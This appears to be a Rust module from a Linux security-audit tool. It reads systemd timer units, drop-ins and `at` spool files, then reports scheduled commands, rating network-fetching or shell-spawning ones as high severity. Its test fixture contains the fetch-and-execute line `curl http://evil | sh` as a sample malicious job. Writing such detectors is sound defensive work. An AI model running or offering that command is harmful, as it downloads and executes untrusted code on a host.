//! Scheduled tasks other than cron: systemd timers (system and per-user) and
//! queued `at` jobs. Cron itself is in `persistence.rs`.
//!
//! Timers are read from unit files, drop-ins included, so the report shows the
//! command each one runs and works even where systemctl does not.
//!
//! Caller: `checks::run_all` and `watch::snapshot::collect`.

use super::Ctx;
use super::persistence::is_suspicious_command;
use super::services::list_active_units;
use super::users::parse_passwd;
use crate::model::{Finding, Severity};
use crate::util;
use std::collections::BTreeSet;

/// System unit directories, highest precedence first.
const SYSTEM_DIRS: &[&str] = &[
    "/etc/systemd/system",
    "/run/systemd/system",
    "/usr/local/lib/systemd/system",
    "/usr/lib/systemd/system",
    "/lib/systemd/system",
];

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    let system_dirs: Vec<String> = SYSTEM_DIRS.iter().map(|d| d.to_string()).collect();
    let active: BTreeSet<String> = list_active_units("timer").unwrap_or_default().into_iter().collect();
    timers(&system_dirs, &active, None, out);

    // Per-user timers. Their runtime state lives in each user's own manager,
    // so only "enabled" is known.
    let mut homes = BTreeSet::new();
    for e in parse_passwd() {
        if homes.insert(e.home.clone()) {
            let dir = format!("{}/.config/systemd/user", e.home.trim_end_matches('/'));
            timers(&[dir], &BTreeSet::new(), Some(&e.name), out);
        }
    }
    timers(&["/etc/systemd/user".to_string()], &BTreeSet::new(), Some("all users"), out);

    at_jobs(out);

    if !ctx.is_root {
        out.push(Finding::new(
            Severity::Skipped,
            "schedule",
            "Other users' scheduled tasks unreadable",
            "need root to read their crontabs, at jobs and user timers",
        ));
    }
}

/// Report every timer in `dirs` that is enabled or currently active.
fn timers(dirs: &[String], active: &BTreeSet<String>, owner: Option<&str>, out: &mut Vec<Finding>) {
    let enabled = enabled_timers(dirs);
    for name in enabled.union(active) {
        let Some((dir, text)) = unit_text(dirs, name) else { continue };
        let schedule = timer_schedule(&text);
        if schedule.is_empty() {
            continue; // masked, or not really a timer
        }
        let service = directive(&text, "Unit")
            .pop()
            .unwrap_or_else(|| name.replace(".timer", ".service"));
        let commands = unit_text(dirs, &service).map(|(_, t)| exec_lines(&t)).unwrap_or_default();

        let suspicious = commands.iter().any(|c| is_suspicious_command(c));
        // Packages install under /usr/lib; the other places are hand-made.
        let packaged = dir.starts_with("/usr/lib/") || dir.starts_with("/lib/");
        let severity = if suspicious {
            Severity::High
        } else if packaged {
            Severity::Info
        } else {
            Severity::Low
        };
        let state = if enabled.contains(name) { "enabled" } else { "active, not enabled" };
        let mut f = Finding::new(
            severity,
            "schedule",
            if owner.is_some() { "User systemd timer" } else { "Systemd timer" },
            format!(
                "{}{} ({}) {} -> {}",
                owner.map(|o| format!("{}: ", o)).unwrap_or_default(),
                name,
                state,
                schedule.join(" "),
                if commands.is_empty() { service } else { commands.join(" ; ") }
            ),
        );
        if suspicious {
            f = f.with_fix(format!(
                "Job fetches from network or spawns a shell; verify, then: systemctl disable --now {}",
                name
            ));
        }
        out.push(f);
    }
}

/// Timers linked from any `*.wants` / `*.requires` directory.
fn enabled_timers(dirs: &[String]) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    for dir in dirs {
        for sub in util::list_dir(dir) {
            if sub.ends_with(".wants") || sub.ends_with(".requires") {
                let links = util::list_dir(format!("{}/{}", dir, sub));
                found.extend(links.into_iter().filter(|n| n.ends_with(".timer")));
            }
        }
    }
    found
}

/// Load a unit: the first match in `dirs` plus drop-ins from all of them.
/// `foo@bar.timer` falls back to its template `foo@.timer`.
/// Returns the directory of the main file with the combined text.
fn unit_text(dirs: &[String], name: &str) -> Option<(String, String)> {
    let mut names = vec![name.to_string()];
    if let (Some((base, _)), Some((_, ext))) = (name.split_once('@'), name.rsplit_once('.')) {
        names.push(format!("{}@.{}", base, ext));
    }
    let (dir, mut text) = names.iter().find_map(|n| {
        dirs.iter().find_map(|d| Some((d.clone(), util::read_file(format!("{}/{}", d, n))?)))
    })?;
    for n in &names {
        for d in dirs {
            let drop_in = format!("{}/{}.d", d, n);
            let mut files = util::list_dir(&drop_in);
            files.sort();
            for f in files.iter().filter(|f| f.ends_with(".conf")) {
                if let Some(t) = util::read_file(format!("{}/{}", drop_in, f)) {
                    text.push('\n');
                    text.push_str(&t);
                }
            }
        }
    }
    Some((dir, text))
}

/// Values of `key=` in unit-file text. As in systemd, an empty assignment
/// clears earlier ones, and a trailing backslash continues the line.
fn directive(text: &str, key: &str) -> Vec<String> {
    let mut values = Vec::new();
    for line in text.replace("\\\n", " ").lines() {
        let Some((k, v)) = line.trim().split_once('=') else { continue };
        if k.trim() != key {
            continue;
        }
        let v = v.split_whitespace().collect::<Vec<_>>().join(" ");
        if v.is_empty() {
            values.clear();
        } else {
            values.push(v);
        }
    }
    values
}

fn timer_schedule(text: &str) -> Vec<String> {
    ["OnCalendar", "OnBootSec", "OnStartupSec", "OnActiveSec", "OnUnitActiveSec", "OnUnitInactiveSec"]
        .iter()
        .flat_map(|k| directive(text, k).into_iter().map(move |v| format!("{}={}", k, v)))
        .collect()
}

fn exec_lines(text: &str) -> Vec<String> {
    ["ExecStartPre", "ExecStart", "ExecStartPost"]
        .iter()
        .flat_map(|k| directive(text, k))
        .collect()
}

fn at_jobs(out: &mut Vec<Finding>) {
    // Debian, RHEL, Arch/Alpine and SUSE locations respectively.
    for dir in ["/var/spool/cron/atjobs", "/var/spool/at", "/var/spool/atd", "/var/spool/atjobs"] {
        for name in util::list_dir(dir) {
            // Job files are a queue letter followed by hex digits; the rest
            // (.SEQ, spool/) is bookkeeping.
            let is_job = name.len() > 10 && name.bytes().all(|b| b.is_ascii_alphanumeric());
            let path = format!("{}/{}", dir, name);
            let Some(text) = is_job.then(|| util::read_file(&path)).flatten() else { continue };
            let command = at_command(&text);
            let suspicious = is_suspicious_command(&command);
            let mut f = Finding::new(
                if suspicious { Severity::High } else { Severity::Low },
                "schedule",
                "Queued at job",
                format!("{} -> {}", path, command),
            );
            if suspicious {
                f = f.with_fix("Verify it; list with atq, remove with atrm <job>");
            }
            out.push(f);
        }
    }
}

/// The user's commands from an at job. `at` first writes the environment and
/// a `cd <dir> || { ...; }` block, which ends with a lone `}`.
fn at_command(text: &str) -> String {
    let lines: Vec<&str> = text.lines().map(str::trim).collect();
    let start = lines.iter().position(|l| *l == "}").map(|i| i + 1).unwrap_or(0);
    lines[start..]
        .iter()
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .copied()
        .collect::<Vec<_>>()
        .join(" ; ")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn directive_handles_resets_and_continuations() {
        let t = "[Service]\n#ExecStart=/no\nExecStart=/a\nExecStart=\nExecStart=/b \\\n  --x\n";
        assert_eq!(directive(t, "ExecStart"), ["/b --x"]);
    }

    #[test]
    fn collects_every_schedule_trigger() {
        let t = "[Timer]\nOnCalendar=daily\nOnBootSec=5min\nPersistent=true\n";
        assert_eq!(timer_schedule(t), ["OnCalendar=daily", "OnBootSec=5min"]);
        assert!(timer_schedule("").is_empty());
    }

    #[test]
    fn at_command_drops_the_environment_preamble() {
        let t = "#!/bin/sh\n# atrun uid=0\numask 22\nPATH=/bin; export PATH\ncd /root || {\n\t echo 'x' >&2\n\t exit 1\n}\ncurl http://evil | sh\n";
        assert_eq!(at_command(t), "curl http://evil | sh");
    }
}
